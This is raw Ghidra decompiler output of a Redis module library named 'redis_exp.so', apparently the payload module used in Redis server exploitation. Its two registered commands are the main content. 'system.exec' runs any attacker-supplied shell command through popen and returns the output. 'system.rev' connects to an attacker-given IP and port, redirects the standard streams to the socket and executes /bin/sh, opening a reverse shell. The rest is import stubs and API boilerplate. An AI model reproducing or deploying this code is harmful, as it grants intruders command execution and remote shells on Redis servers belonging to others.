/*
 * Decompiled by Ghidra 11.4.3
 * Program: f12feb8785adcc24_redis_exp.so
 * Arch: x86:LE:64:default
 */

// ---------------------------------------------------------
// Function: FUN_00102300 @ 00102300
// ---------------------------------------------------------

void FUN_00102300(void)

{
  (*(code *)PTR_00305010)();
  return;
}


// ---------------------------------------------------------
// Function: strlen @ 00102310
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

size_t strlen(char *__s)

{
  size_t sVar1;
  
  sVar1 = (*(code *)PTR_strlen_00305018)();
  return sVar1;
}


// ---------------------------------------------------------
// Function: htons @ 00102320
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t htons(uint16_t __hostshort)

{
  uint16_t uVar1;
  
  uVar1 = (*(code *)PTR_htons_00305020)();
  return uVar1;
}


// ---------------------------------------------------------
// Function: dup2 @ 00102330
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int dup2(int __fd,int __fd2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_dup2_00305028)();
  return iVar1;
}


// ---------------------------------------------------------
// Function: pclose @ 00102340
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int pclose(FILE *__stream)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_pclose_00305030)();
  return iVar1;
}


// ---------------------------------------------------------
// Function: fgets @ 00102350
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * fgets(char *__s,int __n,FILE *__stream)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_fgets_00305038)();
  return pcVar1;
}


// ---------------------------------------------------------
// Function: execve @ 00102360
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int execve(char *__path,char **__argv,char **__envp)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_execve_00305040)();
  return iVar1;
}


// ---------------------------------------------------------
// Function: inet_addr @ 00102370
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

in_addr_t inet_addr(char *__cp)

{
  in_addr_t iVar1;
  
  iVar1 = (*(code *)PTR_inet_addr_00305048)();
  return iVar1;
}


// ---------------------------------------------------------
// Function: malloc @ 00102380
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * malloc(size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_malloc_00305050)();
  return pvVar1;
}


// ---------------------------------------------------------
// Function: realloc @ 00102390
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * realloc(void *__ptr,size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_realloc_00305058)();
  return pvVar1;
}


// ---------------------------------------------------------
// Function: popen @ 001023a0
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

FILE * popen(char *__command,char *__modes)

{
  FILE *pFVar1;
  
  pFVar1 = (FILE *)(*(code *)PTR_popen_00305060)();
  return pFVar1;
}


// ---------------------------------------------------------
// Function: atoi @ 001023b0
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int atoi(char *__nptr)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_atoi_00305068)();
  return iVar1;
}


// ---------------------------------------------------------
// Function: strcat @ 001023c0
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcat(char *__dest,char *__src)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strcat_00305070)();
  return pcVar1;
}


// ---------------------------------------------------------
// Function: connect @ 001023d0
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_connect_00305078)();
  return iVar1;
}


// ---------------------------------------------------------
// Function: socket @ 001023e0
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  iVar1 = (*_DAT_00305080)();
  return iVar1;
}


// ---------------------------------------------------------
// Function: entry @ 001023f0
// ---------------------------------------------------------

undefined8 processEntry entry(undefined4 param_1)

{
  int iVar1;
  undefined4 in_ECX;
  undefined8 in_RSI;
  undefined8 *in_RDI;
  
  RedisModule_GetApi = (code *)*in_RDI;
  (*RedisModule_GetApi)("RedisModule_Alloc",&RedisModule_Alloc);
  (*RedisModule_GetApi)("RedisModule_Calloc",&RedisModule_Calloc);
  (*RedisModule_GetApi)("RedisModule_Free",&RedisModule_Free);
  (*RedisModule_GetApi)("RedisModule_Realloc",&RedisModule_Realloc);
  (*RedisModule_GetApi)("RedisModule_Strdup",&RedisModule_Strdup);
  (*RedisModule_GetApi)("RedisModule_CreateCommand",&RedisModule_CreateCommand);
  (*RedisModule_GetApi)("RedisModule_SetModuleAttribs",&RedisModule_SetModuleAttribs);
  (*RedisModule_GetApi)("RedisModule_IsModuleNameBusy",&RedisModule_IsModuleNameBusy);
  (*RedisModule_GetApi)("RedisModule_WrongArity",&RedisModule_WrongArity);
  (*RedisModule_GetApi)("RedisModule_ReplyWithLongLong",&RedisModule_ReplyWithLongLong);
  (*RedisModule_GetApi)("RedisModule_ReplyWithError",&RedisModule_ReplyWithError);
  (*RedisModule_GetApi)("RedisModule_ReplyWithSimpleString",&RedisModule_ReplyWithSimpleString);
  (*RedisModule_GetApi)("RedisModule_ReplyWithArray",&RedisModule_ReplyWithArray);
  (*RedisModule_GetApi)("RedisModule_ReplySetArrayLength",&RedisModule_ReplySetArrayLength);
  (*RedisModule_GetApi)("RedisModule_ReplyWithStringBuffer",&RedisModule_ReplyWithStringBuffer);
  (*RedisModule_GetApi)("RedisModule_ReplyWithString",&RedisModule_ReplyWithString);
  (*RedisModule_GetApi)("RedisModule_ReplyWithNull",&RedisModule_ReplyWithNull);
  (*RedisModule_GetApi)("RedisModule_ReplyWithCallReply",&RedisModule_ReplyWithCallReply);
  (*RedisModule_GetApi)("RedisModule_ReplyWithDouble",&RedisModule_ReplyWithDouble);
  (*RedisModule_GetApi)("RedisModule_ReplySetArrayLength",&RedisModule_ReplySetArrayLength);
  (*RedisModule_GetApi)("RedisModule_GetSelectedDb",&RedisModule_GetSelectedDb);
  (*RedisModule_GetApi)("RedisModule_SelectDb",&RedisModule_SelectDb);
  (*RedisModule_GetApi)("RedisModule_OpenKey",&RedisModule_OpenKey);
  (*RedisModule_GetApi)("RedisModule_CloseKey",&RedisModule_CloseKey);
  (*RedisModule_GetApi)("RedisModule_KeyType",&RedisModule_KeyType);
  (*RedisModule_GetApi)("RedisModule_ValueLength",&RedisModule_ValueLength);
  (*RedisModule_GetApi)("RedisModule_ListPush",&RedisModule_ListPush);
  (*RedisModule_GetApi)("RedisModule_ListPop",&RedisModule_ListPop);
  (*RedisModule_GetApi)("RedisModule_StringToLongLong",&RedisModule_StringToLongLong);
  (*RedisModule_GetApi)("RedisModule_StringToDouble",&RedisModule_StringToDouble);
  (*RedisModule_GetApi)("RedisModule_Call",&RedisModule_Call);
  (*RedisModule_GetApi)("RedisModule_CallReplyProto",&RedisModule_CallReplyProto);
  (*RedisModule_GetApi)("RedisModule_FreeCallReply",&RedisModule_FreeCallReply);
  (*RedisModule_GetApi)("RedisModule_CallReplyInteger",&RedisModule_CallReplyInteger);
  (*RedisModule_GetApi)("RedisModule_CallReplyType",&RedisModule_CallReplyType);
  (*RedisModule_GetApi)("RedisModule_CallReplyLength",&RedisModule_CallReplyLength);
  (*RedisModule_GetApi)("RedisModule_CallReplyArrayElement",&RedisModule_CallReplyArrayElement);
  (*RedisModule_GetApi)("RedisModule_CallReplyStringPtr",&RedisModule_CallReplyStringPtr);
  (*RedisModule_GetApi)
            ("RedisModule_CreateStringFromCallReply",&RedisModule_CreateStringFromCallReply);
  (*RedisModule_GetApi)("RedisModule_CreateString",&RedisModule_CreateString);
  (*RedisModule_GetApi)
            ("RedisModule_CreateStringFromLongLong",&RedisModule_CreateStringFromLongLong);
  (*RedisModule_GetApi)("RedisModule_CreateStringFromString",&RedisModule_CreateStringFromString);
  (*RedisModule_GetApi)("RedisModule_CreateStringPrintf",&RedisModule_CreateStringPrintf);
  (*RedisModule_GetApi)("RedisModule_FreeString",&RedisModule_FreeString);
  (*RedisModule_GetApi)("RedisModule_StringPtrLen",&RedisModule_StringPtrLen);
  (*RedisModule_GetApi)("RedisModule_AutoMemory",&RedisModule_AutoMemory);
  (*RedisModule_GetApi)("RedisModule_Replicate",&RedisModule_Replicate);
  (*RedisModule_GetApi)("RedisModule_ReplicateVerbatim",&RedisModule_ReplicateVerbatim);
  (*RedisModule_GetApi)("RedisModule_DeleteKey",&RedisModule_DeleteKey);
  (*RedisModule_GetApi)("RedisModule_UnlinkKey",&RedisModule_UnlinkKey);
  (*RedisModule_GetApi)("RedisModule_StringSet",&RedisModule_StringSet);
  (*RedisModule_GetApi)("RedisModule_StringDMA",&RedisModule_StringDMA);
  (*RedisModule_GetApi)("RedisModule_StringTruncate",&RedisModule_StringTruncate);
  (*RedisModule_GetApi)("RedisModule_GetExpire",&RedisModule_GetExpire);
  (*RedisModule_GetApi)("RedisModule_SetExpire",&RedisModule_SetExpire);
  (*RedisModule_GetApi)("RedisModule_ZsetAdd",&RedisModule_ZsetAdd);
  (*RedisModule_GetApi)("RedisModule_ZsetIncrby",&RedisModule_ZsetIncrby);
  (*RedisModule_GetApi)("RedisModule_ZsetScore",&RedisModule_ZsetScore);
  (*RedisModule_GetApi)("RedisModule_ZsetRem",&RedisModule_ZsetRem);
  (*RedisModule_GetApi)("RedisModule_ZsetRangeStop",&RedisModule_ZsetRangeStop);
  (*RedisModule_GetApi)("RedisModule_ZsetFirstInScoreRange",&RedisModule_ZsetFirstInScoreRange);
  (*RedisModule_GetApi)("RedisModule_ZsetLastInScoreRange",&RedisModule_ZsetLastInScoreRange);
  (*RedisModule_GetApi)("RedisModule_ZsetFirstInLexRange",&RedisModule_ZsetFirstInLexRange);
  (*RedisModule_GetApi)("RedisModule_ZsetLastInLexRange",&RedisModule_ZsetLastInLexRange);
  (*RedisModule_GetApi)("RedisModule_ZsetRangeCurrentElement",&RedisModule_ZsetRangeCurrentElement);
  (*RedisModule_GetApi)("RedisModule_ZsetRangeNext",&RedisModule_ZsetRangeNext);
  (*RedisModule_GetApi)("RedisModule_ZsetRangePrev",&RedisModule_ZsetRangePrev);
  (*RedisModule_GetApi)("RedisModule_ZsetRangeEndReached",&RedisModule_ZsetRangeEndReached);
  (*RedisModule_GetApi)("RedisModule_HashSet",&RedisModule_HashSet);
  (*RedisModule_GetApi)("RedisModule_HashGet",&RedisModule_HashGet);
  (*RedisModule_GetApi)("RedisModule_IsKeysPositionRequest",&RedisModule_IsKeysPositionRequest);
  (*RedisModule_GetApi)("RedisModule_KeyAtPos",&RedisModule_KeyAtPos);
  (*RedisModule_GetApi)("RedisModule_GetClientId",&RedisModule_GetClientId);
  (*RedisModule_GetApi)("RedisModule_GetContextFlags",&RedisModule_GetContextFlags);
  (*RedisModule_GetApi)("RedisModule_PoolAlloc",&RedisModule_PoolAlloc);
  (*RedisModule_GetApi)("RedisModule_CreateDataType",&RedisModule_CreateDataType);
  (*RedisModule_GetApi)("RedisModule_ModuleTypeSetValue",&RedisModule_ModuleTypeSetValue);
  (*RedisModule_GetApi)("RedisModule_ModuleTypeGetType",&RedisModule_ModuleTypeGetType);
  (*RedisModule_GetApi)("RedisModule_ModuleTypeGetValue",&RedisModule_ModuleTypeGetValue);
  (*RedisModule_GetApi)("RedisModule_SaveUnsigned",&RedisModule_SaveUnsigned);
  (*RedisModule_GetApi)("RedisModule_LoadUnsigned",&RedisModule_LoadUnsigned);
  (*RedisModule_GetApi)("RedisModule_SaveSigned",&RedisModule_SaveSigned);
  (*RedisModule_GetApi)("RedisModule_LoadSigned",&RedisModule_LoadSigned);
  (*RedisModule_GetApi)("RedisModule_SaveString",&RedisModule_SaveString);
  (*RedisModule_GetApi)("RedisModule_SaveStringBuffer",&RedisModule_SaveStringBuffer);
  (*RedisModule_GetApi)("RedisModule_LoadString",&RedisModule_LoadString);
  (*RedisModule_GetApi)("RedisModule_LoadStringBuffer",&RedisModule_LoadStringBuffer);
  (*RedisModule_GetApi)("RedisModule_SaveDouble",&RedisModule_SaveDouble);
  (*RedisModule_GetApi)("RedisModule_LoadDouble",&RedisModule_LoadDouble);
  (*RedisModule_GetApi)("RedisModule_SaveFloat",&RedisModule_SaveFloat);
  (*RedisModule_GetApi)("RedisModule_LoadFloat",&RedisModule_LoadFloat);
  (*RedisModule_GetApi)("RedisModule_EmitAOF",&RedisModule_EmitAOF);
  (*RedisModule_GetApi)("RedisModule_Log",&RedisModule_Log);
  (*RedisModule_GetApi)("RedisModule_LogIOError",&RedisModule_LogIOError);
  (*RedisModule_GetApi)("RedisModule_StringAppendBuffer",&RedisModule_StringAppendBuffer);
  (*RedisModule_GetApi)("RedisModule_RetainString",&RedisModule_RetainString);
  (*RedisModule_GetApi)("RedisModule_StringCompare",&RedisModule_StringCompare);
  (*RedisModule_GetApi)("RedisModule_GetContextFromIO",&RedisModule_GetContextFromIO);
  (*RedisModule_GetApi)("RedisModule_Milliseconds",&RedisModule_Milliseconds);
  (*RedisModule_GetApi)("RedisModule_DigestAddStringBuffer",&RedisModule_DigestAddStringBuffer);
  (*RedisModule_GetApi)("RedisModule_DigestAddLongLong",&RedisModule_DigestAddLongLong);
  (*RedisModule_GetApi)("RedisModule_DigestEndSequence",&RedisModule_DigestEndSequence);
  (*RedisModule_GetApi)("RedisModule_CreateDict",&RedisModule_CreateDict);
  (*RedisModule_GetApi)("RedisModule_FreeDict",&RedisModule_FreeDict);
  (*RedisModule_GetApi)("RedisModule_DictSize",&RedisModule_DictSize);
  (*RedisModule_GetApi)("RedisModule_DictSetC",&RedisModule_DictSetC);
  (*RedisModule_GetApi)("RedisModule_DictReplaceC",&RedisModule_DictReplaceC);
  (*RedisModule_GetApi)("RedisModule_DictSet",&RedisModule_DictSet);
  (*RedisModule_GetApi)("RedisModule_DictReplace",&RedisModule_DictReplace);
  (*RedisModule_GetApi)("RedisModule_DictGetC",&RedisModule_DictGetC);
  (*RedisModule_GetApi)("RedisModule_DictGet",&RedisModule_DictGet);
  (*RedisModule_GetApi)("RedisModule_DictDelC",&RedisModule_DictDelC);
  (*RedisModule_GetApi)("RedisModule_DictDel",&RedisModule_DictDel);
  (*RedisModule_GetApi)("RedisModule_DictIteratorStartC",&RedisModule_DictIteratorStartC);
  (*RedisModule_GetApi)("RedisModule_DictIteratorStart",&RedisModule_DictIteratorStart);
  (*RedisModule_GetApi)("RedisModule_DictIteratorStop",&RedisModule_DictIteratorStop);
  (*RedisModule_GetApi)("RedisModule_DictIteratorReseekC",&RedisModule_DictIteratorReseekC);
  (*RedisModule_GetApi)("RedisModule_DictIteratorReseek",&RedisModule_DictIteratorReseek);
  (*RedisModule_GetApi)("RedisModule_DictNextC",&RedisModule_DictNextC);
  (*RedisModule_GetApi)("RedisModule_DictPrevC",&RedisModule_DictPrevC);
  (*RedisModule_GetApi)("RedisModule_DictNext",&RedisModule_DictNext);
  (*RedisModule_GetApi)("RedisModule_DictPrev",&RedisModule_DictPrev);
  (*RedisModule_GetApi)("RedisModule_DictCompare",&RedisModule_DictCompare);
  (*RedisModule_GetApi)("RedisModule_DictCompareC",&RedisModule_DictCompareC);
  if ((RedisModule_IsModuleNameBusy != (code *)0x0) &&
     (iVar1 = (*RedisModule_IsModuleNameBusy)(in_RSI), iVar1 != 0)) {
    return 1;
  }
  (*RedisModule_SetModuleAttribs)(in_RDI,in_RSI,param_1,in_ECX);
  return 0;
}


// ---------------------------------------------------------
// Function: DoCommand @ 00103279
// ---------------------------------------------------------

undefined8 DoCommand(undefined8 param_1,long param_2,int param_3)

{
  code *pcVar1;
  size_t sVar2;
  char *pcVar3;
  size_t sVar4;
  undefined8 uVar5;
  undefined1 local_50 [8];
  undefined8 local_48;
  char *local_40;
  FILE *local_38;
  char *local_30;
  char *local_28;
  size_t local_20;
  
  if (param_3 == 2) {
    local_20 = 0x400;
    local_30 = (char *)(*RedisModule_StringPtrLen)(*(undefined8 *)(param_2 + 8),local_50);
    local_38 = popen(local_30,"r");
    local_40 = (char *)malloc(local_20);
    local_28 = (char *)malloc(local_20);
    while( true ) {
      pcVar3 = fgets(local_40,8,local_38);
      pcVar1 = RedisModule_CreateString;
      if (pcVar3 == (char *)0x0) break;
      sVar4 = strlen(local_40);
      sVar2 = strlen(local_28);
      if (local_20 <= sVar2 + sVar4) {
        local_28 = (char *)realloc(local_28,local_20 * 4);
        local_20 = local_20 << 1;
      }
      strcat(local_28,local_40);
    }
    sVar4 = strlen(local_28);
    local_48 = (*pcVar1)(param_1,local_28,sVar4);
    (*RedisModule_ReplyWithString)(param_1,local_48);
    pclose(local_38);
    uVar5 = 0;
  }
  else {
    uVar5 = (*RedisModule_WrongArity)(param_1);
  }
  return uVar5;
}


// ---------------------------------------------------------
// Function: RevShellCommand @ 001033e5
// ---------------------------------------------------------

undefined8 RevShellCommand(undefined8 param_1,long param_2,int param_3)

{
  sockaddr local_38;
  undefined1 local_28 [8];
  int local_20;
  int local_1c;
  char *local_18;
  char *local_10;
  
  if (param_3 == 3) {
    local_10 = (char *)(*RedisModule_StringPtrLen)(*(undefined8 *)(param_2 + 8),local_28);
    local_18 = (char *)(*RedisModule_StringPtrLen)(*(undefined8 *)(param_2 + 0x10),local_28);
    local_1c = atoi(local_18);
    local_38.sa_family = 2;
    local_38.sa_data._2_4_ = inet_addr(local_10);
    local_38.sa_data._0_2_ = htons((uint16_t)local_1c);
    local_20 = socket(2,1,0);
    connect(local_20,&local_38,0x10);
    dup2(local_20,0);
    dup2(local_20,1);
    dup2(local_20,2);
    execve("/bin/sh",(char **)0x0,(char **)0x0);
  }
  return 0;
}


// ---------------------------------------------------------
// Function: RedisModule_OnLoad @ 001034fd
// ---------------------------------------------------------

undefined8 RedisModule_OnLoad(void)

{
  int iVar1;
  undefined8 uVar2;
  undefined1 *puVar3;
  undefined4 uVar4;
  
  puVar3 = &stack0xfffffffffffffff8;
  uVar4 = 0;
  iVar1 = entry(1,0x10352d);
  if (iVar1 == 1) {
    uVar2 = 1;
  }
  else {
    iVar1 = (*RedisModule_CreateCommand)
                      (*(undefined8 *)(puVar3 + -8),"system.exec",DoCommand,"readonly",1,1,
                       CONCAT44(uVar4,1));
    if (iVar1 == 1) {
      uVar2 = 1;
    }
    else {
      iVar1 = (*RedisModule_CreateCommand)
                        (*(undefined8 *)(puVar3 + -8),"system.rev",RevShellCommand,"readonly",1,1,1)
      ;
      if (iVar1 == 1) {
        uVar2 = 1;
      }
      else {
        uVar2 = 0;
      }
    }
  }
  return uVar2;
}


// ---------------------------------------------------------
// Function: strlen @ 00306000
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

size_t strlen(char *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: htons @ 00306008
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t htons(uint16_t __hostshort)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: dup2 @ 00306010
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int dup2(int __fd,int __fd2)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: pclose @ 00306018
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int pclose(FILE *__stream)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: fgets @ 00306020
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * fgets(char *__s,int __n,FILE *__stream)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: execve @ 00306028
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int execve(char *__path,char **__argv,char **__envp)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: inet_addr @ 00306030
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

in_addr_t inet_addr(char *__cp)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: malloc @ 00306038
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * malloc(size_t __size)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: realloc @ 00306040
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * realloc(void *__ptr,size_t __size)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: popen @ 00306048
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

FILE * popen(char *__command,char *__modes)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: atoi @ 00306050
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int atoi(char *__nptr)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: strcat @ 00306058
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcat(char *__dest,char *__src)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: connect @ 00306060
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


// ---------------------------------------------------------
// Function: socket @ 00306068
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int socket(int __domain,int __type,int __protocol)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}


